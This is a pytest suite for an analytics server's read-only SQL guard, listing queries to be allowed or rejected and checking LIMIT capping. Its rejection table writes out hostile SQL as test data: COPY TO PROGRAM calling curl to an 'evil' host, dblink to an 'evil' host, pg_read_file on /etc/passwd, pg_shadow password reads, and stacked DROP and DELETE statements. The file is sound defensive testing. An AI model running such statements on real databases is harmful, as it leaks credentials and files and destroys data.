"""SPEC §3 guard.py: check_sql allow/reject table, reasons, LIMIT capping, regenerated SQL."""

from __future__ import annotations

import dataclasses

import pytest
import sqlglot
from sqlglot import exp
from sqlglot.optimizer.normalize_identifiers import normalize_identifiers
from support import DANGEROUS_FUNCTIONS, LISTED_ALLOWED_FUNCTIONS, TABLES

ALLOWED = frozenset(TABLES)


def check(sql: str, max_rows: int = 1000, allowed=ALLOWED):
    from analytics_mcp.guard import check_sql

    return check_sql(sql, allowed, max_rows=max_rows)


def _root(sql: str) -> exp.Expression:
    statements = [s for s in sqlglot.parse(sql, read="postgres") if s is not None]
    assert len(statements) == 1, sql
    return statements[0]


def _limit_value(sql: str):
    """The integer of the outermost LIMIT/FETCH of the returned SQL (None when absent)."""
    node = _root(sql).args.get("limit")
    if node is None:
        return None
    value = node.args.get("count") if isinstance(node, exp.Fetch) else node.expression
    assert isinstance(value, exp.Literal) and value.is_int, f"limit is not an integer: {sql}"
    return int(value.this)


def _canonical(tree: exp.Expression) -> str:
    """Comment-free SQL with unquoted identifiers folded the way Postgres folds them."""
    return normalize_identifiers(tree, dialect="postgres").sql(dialect="postgres", comments=False)


def _same_tree(a: str, b: str) -> bool:
    return _canonical(_root(a)) == _canonical(_root(b))


# --------------------------------------------------------------------------------------
# Allowed queries
# --------------------------------------------------------------------------------------

ALLOWED_SQL = {
    "plain": "SELECT * FROM customers",
    "columns": "SELECT id, name, country FROM customers WHERE segment = 'smb'",
    "schema_qualified": "SELECT c.id FROM saas.customers c",
    "schema_qualified_upper": "SELECT * FROM SAAS.CUSTOMERS",
    "quoted_identifiers": 'SELECT "id", "name" FROM "saas"."customers"',
    "quoted_table_only": 'SELECT * FROM "plans"',
    "lowercase_keywords": "select id from plans where tier = 'self_serve' order by id",
    "mixed_case_table": "SELECT id FROM Customers",
    "trailing_semicolon": "SELECT * FROM plans;",
    "no_table": "SELECT 1",
    "line_comment": "-- monthly revenue\nSELECT sum(mrr) FROM subscriptions",
    "block_comment": "SELECT /* the id */ id FROM customers /* trailing */",
    "comment_with_write_keyword": "SELECT id FROM customers -- DELETE FROM customers",
    "comment_with_semicolon": "SELECT 1 /* ; DROP TABLE customers */",
    "string_with_write_keywords": "SELECT 'DROP TABLE customers; DELETE FROM plans' AS s",
    "dollar_string": "SELECT $$DELETE FROM customers$$ AS s",
    "join": (
        "SELECT c.country, sum(s.mrr) FROM customers c "
        "JOIN subscriptions s ON s.customer_id = c.id GROUP BY c.country"
    ),
    "left_join_using": "SELECT * FROM invoices i LEFT JOIN payments p ON p.invoice_id = i.id",
    "all_six_tables": (
        "SELECT count(*) FROM plans p JOIN subscriptions s ON s.plan_id = p.id "
        "JOIN customers c ON c.id = s.customer_id JOIN invoices i ON i.subscription_id = s.id "
        "LEFT JOIN payments y ON y.invoice_id = i.id "
        "LEFT JOIN support_tickets t ON t.customer_id = c.id"
    ),
    "cte": (
        "WITH active AS (SELECT * FROM subscriptions WHERE end_date IS NULL) "
        "SELECT count(*) FROM active"
    ),
    "cte_named_like_catalog_table": "WITH pg_shadow AS (SELECT 1 AS x) SELECT x FROM pg_shadow",
    "multiple_ctes": (
        "WITH a AS (SELECT customer_id FROM subscriptions), b AS (SELECT customer_id FROM a) "
        "SELECT count(*) FROM b"
    ),
    "recursive_cte": (
        "WITH RECURSIVE n AS (SELECT 1 AS i UNION ALL SELECT i + 1 FROM n WHERE i < 5) "
        "SELECT i FROM n"
    ),
    "union": "SELECT id FROM customers UNION SELECT customer_id FROM subscriptions",
    "union_all": "SELECT country FROM customers UNION ALL SELECT 'XX'",
    "intersect": "SELECT id FROM customers INTERSECT SELECT customer_id FROM support_tickets",
    "except": "SELECT id FROM customers EXCEPT SELECT customer_id FROM subscriptions",
    "subquery_in_from": "SELECT t.n FROM (SELECT count(*) AS n FROM customers) t",
    "subquery_in_where": (
        "SELECT * FROM customers WHERE id IN (SELECT customer_id FROM subscriptions)"
    ),
    "subquery_in_select": (
        "SELECT id, (SELECT count(*) FROM support_tickets t WHERE t.customer_id = c.id) "
        "FROM customers c"
    ),
    "exists": (
        "SELECT * FROM customers c WHERE EXISTS "
        "(SELECT 1 FROM support_tickets t WHERE t.customer_id = c.id)"
    ),
    "lateral": (
        "SELECT * FROM customers c, LATERAL (SELECT * FROM subscriptions s "
        "WHERE s.customer_id = c.id ORDER BY start_date DESC LIMIT 1) l"
    ),
    "odd_case_functions": (
        "SELECT COUNT(*), Sum(mrr), aVg(seats), DATE_TRUNC('month', start_date) "
        "FROM subscriptions GROUP BY 4"
    ),
    "odd_case_less_common_functions": (
        "SELECT AGE(signup_date), Make_Date(2025, 1, 1), TO_CHAR(signup_date, 'YYYY'), "
        "Date_Part('year', signup_date), GENERATE_SERIES(1, 2) FROM customers"
    ),
    "casts": (
        "SELECT id::text, CAST(mrr AS numeric(10,2)), '2025-01-01'::date, "
        "CAST(seats AS double precision) FROM subscriptions"
    ),
    "typed_literals": "SELECT * FROM customers WHERE signup_date >= DATE '2025-01-01'",
    "interval_arithmetic": "SELECT signup_date + interval '1 month' FROM customers",
    "case_when": (
        "SELECT CASE WHEN seats > 10 THEN 'big' ELSE 'small' END AS size FROM subscriptions"
    ),
    "operators": (
        "SELECT name || ' (' || country || ')' FROM customers "
        "WHERE name LIKE 'A%' AND country IN ('DE', 'FR') AND id BETWEEN 1 AND 100 "
        "AND NOT (segment = 'smb') AND signup_date IS NOT NULL"
    ),
    "aggregates": (
        "SELECT count(DISTINCT customer_id), sum(mrr), avg(mrr), min(mrr), max(mrr), "
        "stddev(mrr), bool_and(seats > 0), bool_or(seats > 50), "
        "string_agg(DISTINCT plan_id::text, ','), array_agg(id) FROM subscriptions"
    ),
    "ordered_set_aggregates": (
        "SELECT percentile_cont(0.5) WITHIN GROUP (ORDER BY mrr), "
        "percentile_disc(0.9) WITHIN GROUP (ORDER BY mrr), "
        "mode() WITHIN GROUP (ORDER BY plan_id) FROM subscriptions"
    ),
    "filter_clause": "SELECT count(*) FILTER (WHERE status = 'paid') FROM invoices",
    "date_functions": (
        "SELECT date_trunc('month', signup_date), date_part('year', signup_date), "
        "extract(month FROM signup_date), age(signup_date), make_date(2025, 1, 1), "
        "to_char(signup_date, 'YYYY-MM'), now(), current_date FROM customers"
    ),
    "epoch_hours": (
        "SELECT extract(epoch FROM closed_at - opened_at) / 3600 FROM support_tickets "
        "WHERE closed_at IS NOT NULL"
    ),
    "generate_series_in_from": (
        "SELECT m FROM generate_series('2025-01-01'::date, '2025-12-01'::date, "
        "interval '1 month') AS g(m)"
    ),
    "generate_series_in_select": "SELECT generate_series(1, 3)",
    "maths": (
        "SELECT round(mrr, 2), floor(mrr), ceil(mrr), abs(mrr - 100), greatest(seats, 1), "
        "least(seats, 100), coalesce(end_date, current_date), nullif(seats, 0), ln(2), "
        "power(seats, 2), sqrt(seats) FROM subscriptions"
    ),
    "strings": (
        "SELECT lower(name), upper(country), length(name), substring(name FROM 1 FOR 3), "
        "trim(name), concat(name, '-', country) FROM customers"
    ),
    "window_functions": (
        "SELECT id, row_number() OVER (PARTITION BY customer_id ORDER BY start_date), "
        "rank() OVER (ORDER BY mrr DESC), dense_rank() OVER (ORDER BY mrr), "
        "lag(mrr) OVER w, lead(mrr) OVER w, first_value(mrr) OVER w, last_value(mrr) OVER w, "
        "ntile(4) OVER (ORDER BY mrr) FROM subscriptions "
        "WINDOW w AS (PARTITION BY customer_id ORDER BY start_date)"
    ),
    "group_having_order": (
        "SELECT country, count(*) AS n FROM customers GROUP BY country HAVING count(*) > 5 "
        "ORDER BY n DESC, country"
    ),
    "distinct": "SELECT DISTINCT segment FROM customers",
    "injection_shaped_where": "SELECT * FROM customers WHERE id = 1 OR 1 = 1",
}


@pytest.mark.parametrize("sql", ALLOWED_SQL.values(), ids=ALLOWED_SQL.keys())
def test_allowed(sql):
    result = check(sql)
    assert result.ok is True, result.reason
    assert result.reason is None
    assert isinstance(result.sql, str) and result.sql.strip()


@pytest.mark.parametrize("sql", ALLOWED_SQL.values(), ids=ALLOWED_SQL.keys())
def test_allowed_sql_is_one_capped_select_that_passes_again(sql):
    """The returned SQL is what runs: it must itself be a single SELECT that passes the
    guard unchanged, with a top-level LIMIT no larger than max_rows + 1."""
    result = check(sql, max_rows=50)
    statements = [s for s in sqlglot.parse(result.sql, read="postgres") if s is not None]
    assert len(statements) == 1
    assert isinstance(statements[0], exp.Select | exp.SetOperation)
    assert _limit_value(result.sql) <= 51
    again = check(result.sql, max_rows=50)
    assert again.ok, again.reason
    assert again.sql == result.sql


@pytest.mark.parametrize("sql", ALLOWED_SQL.values(), ids=ALLOWED_SQL.keys())
def test_allowed_sql_keeps_the_query_meaning(sql):
    """Apart from the LIMIT, the returned SQL is the input regenerated by sqlglot."""
    result = check(sql)
    original = _root(sql)
    regenerated = _root(result.sql)
    original.set("limit", None)
    regenerated.set("limit", None)
    assert _canonical(regenerated) == _canonical(original)


# --------------------------------------------------------------------------------------
# Rejected queries
# --------------------------------------------------------------------------------------

REJECTED_SQL = {
    # empty / unparseable
    "empty": "",
    "whitespace": "   \n\t ",
    "only_semicolon": ";",
    "only_comment": "-- nothing here",
    "garbage": "SELEC * FRM customers",
    "unbalanced": "SELECT (1 FROM customers",
    # more than one statement
    "two_selects": "SELECT * FROM customers; SELECT * FROM plans",
    "select_then_drop": "SELECT 1; DROP TABLE customers",
    "comment_then_drop": "SELECT 1 -- harmless\n; DROP TABLE customers",
    "select_then_delete": "SELECT id FROM customers; DELETE FROM customers",
    # not a SELECT at the root
    "insert": "INSERT INTO customers (id, name) VALUES (9999, 'x')",
    "insert_select": "INSERT INTO plans SELECT * FROM plans",
    "update": "UPDATE subscriptions SET mrr = 0",
    "delete": "DELETE FROM customers",
    "merge": "MERGE INTO customers c USING plans p ON c.id = p.id WHEN MATCHED THEN DELETE",
    "create_table": "CREATE TABLE notes (id int)",
    "create_table_as": "CREATE TABLE notes AS SELECT * FROM customers",
    "create_temp": "CREATE TEMP TABLE notes (id int)",
    "create_view": "CREATE VIEW v AS SELECT * FROM customers",
    "create_function": "CREATE FUNCTION f() RETURNS int AS 'SELECT 1' LANGUAGE sql",
    "create_extension": "CREATE EXTENSION dblink",
    "drop": "DROP TABLE customers",
    "alter": "ALTER TABLE customers ADD COLUMN notes text",
    "truncate": "TRUNCATE customers",
    "grant": "GRANT ALL ON customers TO PUBLIC",
    "revoke": "REVOKE SELECT ON customers FROM PUBLIC",
    "copy_to_file": "COPY customers TO '/tmp/customers.csv'",
    "copy_to_program": "COPY (SELECT * FROM customers) TO PROGRAM 'curl http://evil'",
    "set": "SET statement_timeout = 0",
    "set_local": "SET LOCAL statement_timeout = 0",
    "set_role": "SET ROLE amcp",
    "reset": "RESET ALL",
    "begin": "BEGIN",
    "commit": "COMMIT",
    "rollback": "ROLLBACK",
    "start_transaction": "START TRANSACTION",
    "vacuum": "VACUUM",
    "analyze": "ANALYZE customers",
    "lock": "LOCK TABLE customers",
    "do_block": "DO $$ BEGIN DELETE FROM customers; END $$",
    "call": "CALL do_something()",
    "prepare": "PREPARE p AS SELECT 1",
    "execute": "EXECUTE p",
    "explain": "EXPLAIN SELECT * FROM customers",
    "explain_analyze_delete": "EXPLAIN ANALYZE DELETE FROM customers",
    "show": "SHOW search_path",
    "listen": "LISTEN channel",
    "notify": "NOTIFY channel",
    "comment_on": "COMMENT ON TABLE customers IS 'pwned'",
    "values_root": "VALUES (1), (2)",
    # data-modifying CTEs
    "cte_delete": "WITH x AS (DELETE FROM customers RETURNING *) SELECT * FROM x",
    "cte_update": (
        "WITH u AS (UPDATE subscriptions SET mrr = 0 RETURNING id) SELECT count(*) FROM u"
    ),
    "cte_insert": "WITH i AS (INSERT INTO plans (id) VALUES (9) RETURNING id) SELECT * FROM i",
    "cte_delete_in_union": (
        "WITH d AS (DELETE FROM customers RETURNING id) SELECT id FROM d UNION SELECT 1"
    ),
    "cte_delete_second": (
        "WITH a AS (SELECT 1 AS x), d AS (DELETE FROM payments RETURNING id) SELECT * FROM a"
    ),
    "nested_cte_delete": (
        "SELECT * FROM (WITH d AS (DELETE FROM customers RETURNING id) SELECT id FROM d) t"
    ),
    # SELECT INTO
    "select_into": "SELECT * INTO notes FROM customers",
    "select_into_temp": "SELECT id INTO TEMP t FROM customers",
    "select_into_allowed_name": "SELECT * INTO customers FROM plans",
    # locking clauses
    "for_update": "SELECT * FROM customers FOR UPDATE",
    "for_share": "SELECT * FROM customers FOR SHARE",
    "for_no_key_update": "SELECT * FROM customers FOR NO KEY UPDATE",
    "for_key_share": "SELECT * FROM customers FOR KEY SHARE",
    "for_update_skip_locked": "SELECT * FROM customers FOR UPDATE SKIP LOCKED",
    "for_update_of": "SELECT * FROM customers c FOR UPDATE OF c",
    "for_update_in_subquery": "SELECT * FROM (SELECT * FROM customers FOR UPDATE) t",
    "for_update_in_cte": "WITH c AS (SELECT * FROM customers FOR UPDATE) SELECT * FROM c",
    "for_share_in_union": "SELECT id FROM customers UNION SELECT id FROM plans FOR SHARE",
    # tables outside the allowlist / other schemas
    "unknown_table": "SELECT * FROM users",
    "pg_shadow": "SELECT * FROM pg_shadow",
    "pg_authid_qualified": "SELECT * FROM pg_catalog.pg_authid",
    "pg_catalog_quoted": 'SELECT * FROM "pg_catalog"."pg_shadow"',
    "pg_catalog_upper": "SELECT * FROM PG_CATALOG.PG_ROLES",
    "pg_user": "SELECT usename FROM pg_user",
    "pg_stat_activity": "SELECT query FROM pg_stat_activity",
    "information_schema": "SELECT * FROM information_schema.tables",
    "information_schema_columns": "SELECT column_name FROM information_schema.columns",
    "public_schema": "SELECT * FROM public.customers",
    "other_schema": "SELECT * FROM other.customers",
    "catalog_qualified_pg_catalog": "SELECT * FROM amcp.pg_catalog.pg_authid",
    "table_shorthand": "TABLE pg_shadow",
    "join_disallowed": "SELECT * FROM customers c JOIN pg_roles r ON true",
    "subquery_in_from_disallowed": "SELECT * FROM (SELECT * FROM pg_stat_activity) t",
    "subquery_in_where_disallowed": (
        "SELECT * FROM customers WHERE id IN (SELECT usesysid FROM pg_user)"
    ),
    "subquery_in_select_disallowed": (
        "SELECT (SELECT passwd FROM pg_shadow LIMIT 1) FROM customers"
    ),
    "exists_disallowed": "SELECT 1 FROM customers WHERE EXISTS (SELECT 1 FROM pg_authid)",
    "union_branch_disallowed": "SELECT id FROM customers UNION SELECT oid FROM pg_class",
    "cte_body_disallowed": (
        "WITH customers AS (SELECT * FROM pg_catalog.pg_shadow) SELECT * FROM customers"
    ),
    "qualified_name_shadowed_by_cte": (
        "WITH pg_authid AS (SELECT 1 AS x) SELECT * FROM pg_catalog.pg_authid"
    ),
    "lateral_disallowed": ("SELECT * FROM customers c, LATERAL (SELECT * FROM pg_settings) s"),
    # functions outside the allowlist, anywhere in the tree
    "pg_sleep": "SELECT pg_sleep(1)",
    "pg_sleep_upper": "SELECT PG_SLEEP(1)",
    "pg_sleep_mixed_case": "SELECT Pg_Sleep(1)",
    "pg_sleep_quoted": 'SELECT "pg_sleep"(1)',
    "pg_sleep_schema_qualified": "SELECT pg_catalog.pg_sleep(1)",
    "pg_sleep_in_where_subquery": "SELECT * FROM customers WHERE id = (SELECT pg_sleep(10))",
    "pg_sleep_in_cte": "WITH s AS (SELECT pg_sleep(5)) SELECT * FROM s",
    "pg_sleep_in_from_subquery": "SELECT * FROM (SELECT pg_sleep(5) AS x) t",
    "pg_sleep_in_select_subquery": "SELECT (SELECT pg_sleep(5)) FROM customers",
    "pg_sleep_in_order_by": "SELECT id FROM customers ORDER BY pg_sleep(0.1)",
    "pg_sleep_in_group_by": "SELECT count(*) FROM customers GROUP BY pg_sleep(1)",
    "pg_sleep_in_having": "SELECT count(*) FROM customers HAVING pg_sleep(1) IS NULL",
    "pg_sleep_in_join_on": "SELECT * FROM customers JOIN plans ON pg_sleep(1) IS NULL",
    "pg_sleep_in_case": "SELECT CASE WHEN true THEN pg_sleep(1) END",
    "pg_sleep_in_cast": "SELECT pg_sleep(1)::text",
    "pg_sleep_in_exists": "SELECT * FROM customers WHERE EXISTS (SELECT pg_sleep(1))",
    "pg_sleep_in_filter": "SELECT count(*) FILTER (WHERE pg_sleep(1) IS NULL) FROM customers",
    "pg_sleep_in_window": "SELECT row_number() OVER (ORDER BY pg_sleep(0)) FROM customers",
    "pg_sleep_in_union_branch": "SELECT 1 UNION SELECT pg_sleep(1)::int",
    "pg_sleep_in_limit": "SELECT * FROM customers LIMIT (SELECT pg_sleep(1))::int",
    "pg_sleep_inside_allowed_function": "SELECT coalesce(pg_sleep(1)::text, 'x')",
    "pg_sleep_as_table_function": "SELECT * FROM pg_sleep(1)",
    "pg_read_file": "SELECT pg_read_file('/etc/passwd')",
    "pg_read_binary_file": "SELECT pg_read_binary_file('/etc/passwd')",
    "pg_ls_dir_in_from": "SELECT * FROM pg_ls_dir('.')",
    "pg_ls_dir_lateral": "SELECT * FROM customers c, LATERAL pg_ls_dir('.') f",
    "lo_import": "SELECT lo_import('/etc/passwd')",
    "lo_export": "SELECT lo_export(1, '/tmp/x')",
    "dblink": "SELECT * FROM dblink('host=evil', 'SELECT 1') AS t(a int)",
    "dblink_exec": "SELECT dblink_exec('host=evil', 'DROP TABLE customers')",
    "set_config": "SELECT set_config('statement_timeout', '0', false)",
    "current_setting": "SELECT current_setting('data_directory')",
    "version": "SELECT version()",
    "query_to_xml": "SELECT query_to_xml('DELETE FROM customers', true, true, '')",
    "pg_terminate_backend": "SELECT pg_terminate_backend(1)",
    "nextval": "SELECT nextval('customers_id_seq')",
    "txid_current": "SELECT txid_current()",
    "pg_advisory_lock": "SELECT pg_advisory_lock(1)",
}


@pytest.mark.parametrize("sql", REJECTED_SQL.values(), ids=REJECTED_SQL.keys())
def test_rejected(sql):
    result = check(sql)
    assert result.ok is False
    assert result.sql is None
    assert isinstance(result.reason, str) and result.reason.strip()


def test_check_sql_never_raises_on_hostile_input():
    for sql in ["\x00", "'", '"', "$$", "/*", "SELECT '", "SELECT 1 /* unterminated", "😀"]:
        result = check(sql)
        assert result.ok is False
        assert result.reason


# --------------------------------------------------------------------------------------
# Reasons name the problem
# --------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM customers; SELECT * FROM plans",
        "SELECT 1; DROP TABLE customers",
    ],
)
def test_reason_for_multiple_statements(sql):
    assert "statement" in check(sql).reason.lower()


@pytest.mark.parametrize(
    "sql, name",
    [
        ("SELECT * FROM users", "users"),
        ("SELECT * FROM pg_shadow", "pg_shadow"),
        ("SELECT * FROM customers WHERE id IN (SELECT usesysid FROM pg_user)", "pg_user"),
        ("SELECT id FROM customers UNION SELECT oid FROM pg_class", "pg_class"),
    ],
)
def test_reason_names_the_table(sql, name):
    assert name in check(sql).reason.lower()


@pytest.mark.parametrize(
    "sql, names",
    [
        ("SELECT * FROM pg_catalog.pg_authid", ("pg_catalog", "pg_authid")),
        ("SELECT * FROM information_schema.tables", ("information_schema",)),
        ("SELECT * FROM public.customers", ("public",)),
    ],
)
def test_reason_names_the_schema_or_table(sql, names):
    reason = check(sql).reason.lower()
    assert any(name in reason for name in names), reason


@pytest.mark.parametrize(
    "sql, name",
    [
        ("SELECT pg_sleep(1)", "pg_sleep"),
        ("SELECT PG_SLEEP(1)", "pg_sleep"),
        ("SELECT * FROM customers WHERE id = (SELECT pg_read_file('x'))", "pg_read_file"),
        ("SELECT set_config('a', 'b', false)", "set_config"),
        ("SELECT * FROM pg_ls_dir('.')", "pg_ls_dir"),
        ("SELECT version()", "version"),
    ],
)
def test_reason_names_the_function(sql, name):
    assert name in check(sql).reason.lower()


@pytest.mark.parametrize(
    "sql", ["SELECT * INTO notes FROM customers", "SELECT * INTO customers FROM plans"]
)
def test_reason_for_select_into(sql):
    assert "into" in check(sql).reason.lower()


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM customers FOR UPDATE",
        "SELECT * FROM customers FOR SHARE",
        "SELECT * FROM (SELECT * FROM customers FOR UPDATE) t",
    ],
)
def test_reason_for_locking_clause(sql):
    reason = check(sql).reason.lower()
    assert any(word in reason for word in ("lock", "for update", "for share")), reason


# --------------------------------------------------------------------------------------
# LIMIT: capped at max_rows + 1, so the database layer can tell that more rows exist
# (SPEC §3 as amended by §12 "Truncation is real")
# --------------------------------------------------------------------------------------


def test_limit_added_when_missing():
    result = check("SELECT id FROM customers")
    assert _limit_value(result.sql) == 1001
    assert _same_tree(result.sql, "SELECT id FROM customers LIMIT 1001")


def test_limit_added_uses_max_rows_plus_one():
    result = check("SELECT id FROM customers", max_rows=25)
    assert _limit_value(result.sql) == 26


def test_smaller_limit_is_kept():
    result = check("SELECT id FROM customers ORDER BY id LIMIT 5")
    assert _limit_value(result.sql) == 5
    assert _same_tree(result.sql, "SELECT id FROM customers ORDER BY id LIMIT 5")


def test_limit_equal_to_max_rows_is_kept():
    assert _limit_value(check("SELECT id FROM customers LIMIT 1000").sql) == 1000


def test_limit_of_max_rows_plus_one_is_kept():
    assert _limit_value(check("SELECT id FROM customers LIMIT 1001").sql) == 1001
    assert _limit_value(check("SELECT id FROM customers LIMIT 11", max_rows=10).sql) == 11


def test_larger_limit_is_capped():
    result = check("SELECT id FROM customers LIMIT 5000")
    assert _limit_value(result.sql) == 1001
    assert _same_tree(result.sql, "SELECT id FROM customers LIMIT 1001")
    assert _limit_value(check("SELECT id FROM customers LIMIT 1002").sql) == 1001


def test_larger_limit_is_capped_to_custom_max_rows():
    assert _limit_value(check("SELECT id FROM customers LIMIT 50", max_rows=10).sql) == 11


def test_offset_is_preserved():
    result = check("SELECT id FROM customers ORDER BY id LIMIT 5000 OFFSET 20")
    assert _limit_value(result.sql) == 1001
    offset = _root(result.sql).args.get("offset")
    assert offset is not None and int(offset.expression.this) == 20


def test_offset_without_limit_gets_limit():
    result = check("SELECT id FROM customers ORDER BY id OFFSET 20")
    assert _limit_value(result.sql) == 1001
    assert _root(result.sql).args.get("offset") is not None


def test_limit_on_set_operation_is_at_the_top_level():
    result = check("SELECT id FROM customers UNION SELECT customer_id FROM subscriptions")
    assert isinstance(_root(result.sql), exp.SetOperation)
    assert _limit_value(result.sql) == 1001


def test_limit_on_set_operation_is_capped():
    result = check("SELECT id FROM customers UNION SELECT id FROM plans LIMIT 5000")
    assert _limit_value(result.sql) == 1001


def test_inner_limits_do_not_satisfy_the_outer_cap():
    sqls = [
        "SELECT * FROM (SELECT * FROM customers LIMIT 5) t",
        "WITH x AS (SELECT * FROM customers LIMIT 5) SELECT * FROM x",
        "SELECT * FROM customers WHERE id IN (SELECT customer_id FROM subscriptions LIMIT 3)",
        "(SELECT id FROM customers LIMIT 5) UNION (SELECT id FROM plans)",
    ]
    for sql in sqls:
        assert _limit_value(check(sql).sql) == 1001, sql


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM customers LIMIT ALL",
        "SELECT * FROM customers LIMIT NULL",
        "SELECT * FROM customers LIMIT 10 * 1000",
        "SELECT * FROM customers LIMIT (SELECT 100000)",
        "SELECT * FROM customers LIMIT '5000'",
        "SELECT * FROM customers LIMIT 99999999999",
        "SELECT * FROM customers FETCH FIRST 100000 ROWS ONLY",
        "SELECT * FROM customers FETCH FIRST 50 PERCENT ROWS ONLY",
        "SELECT * FROM customers ORDER BY id FETCH FIRST 5000 ROWS WITH TIES",
    ],
)
def test_unusual_limits_never_escape_the_cap(sql):
    """Either reject, or end up with a plain integer row limit of at most max_rows + 1."""
    result = check(sql)
    if not result.ok:
        assert result.reason
        return
    root = _root(result.sql)
    node = root.args.get("limit")
    assert node is not None
    if isinstance(node, exp.Fetch):
        options = node.args.get("limit_options")
        assert not (options and (options.args.get("percent") or options.args.get("with_ties")))
    assert _limit_value(result.sql) <= 1001


def test_small_fetch_first_is_not_widened():
    result = check("SELECT * FROM customers ORDER BY id FETCH FIRST 3 ROWS ONLY")
    if result.ok:
        assert _limit_value(result.sql) == 3


# --------------------------------------------------------------------------------------
# Allowlists and result type
# --------------------------------------------------------------------------------------


def test_allowed_functions_cover_the_spec_list():
    from analytics_mcp.guard import ALLOWED_FUNCTIONS

    assert isinstance(ALLOWED_FUNCTIONS, frozenset)
    assert LISTED_ALLOWED_FUNCTIONS <= ALLOWED_FUNCTIONS, sorted(
        LISTED_ALLOWED_FUNCTIONS - ALLOWED_FUNCTIONS
    )
    assert all(name == name.lower() for name in ALLOWED_FUNCTIONS)


def test_allowed_functions_exclude_dangerous_ones():
    from analytics_mcp.guard import ALLOWED_FUNCTIONS

    assert not (DANGEROUS_FUNCTIONS & ALLOWED_FUNCTIONS)
    assert not any(name.startswith(("pg_", "lo_", "dblink")) for name in ALLOWED_FUNCTIONS)


@pytest.mark.parametrize("name", sorted(DANGEROUS_FUNCTIONS))
def test_every_dangerous_function_is_rejected(name):
    assert check(f"SELECT {name}(1)").ok is False
    assert check(f"SELECT * FROM customers WHERE id = (SELECT {name}('x'))").ok is False


def test_allowed_tables_are_respected():
    only_plans = frozenset({"plans"})
    assert check("SELECT * FROM plans", allowed=only_plans).ok
    assert check("SELECT * FROM saas.plans", allowed=only_plans).ok
    assert not check("SELECT * FROM customers", allowed=only_plans).ok
    assert not check(
        "SELECT * FROM plans WHERE id IN (SELECT plan_id FROM subscriptions)", allowed=only_plans
    ).ok


def test_guard_result_is_frozen_dataclass():
    from analytics_mcp.guard import GuardResult

    result = GuardResult(ok=False, sql=None, reason="nope")
    with pytest.raises(dataclasses.FrozenInstanceError):
        result.ok = True  # type: ignore[misc]
    assert check("SELECT 1") == GuardResult(ok=True, sql=check("SELECT 1").sql, reason=None)
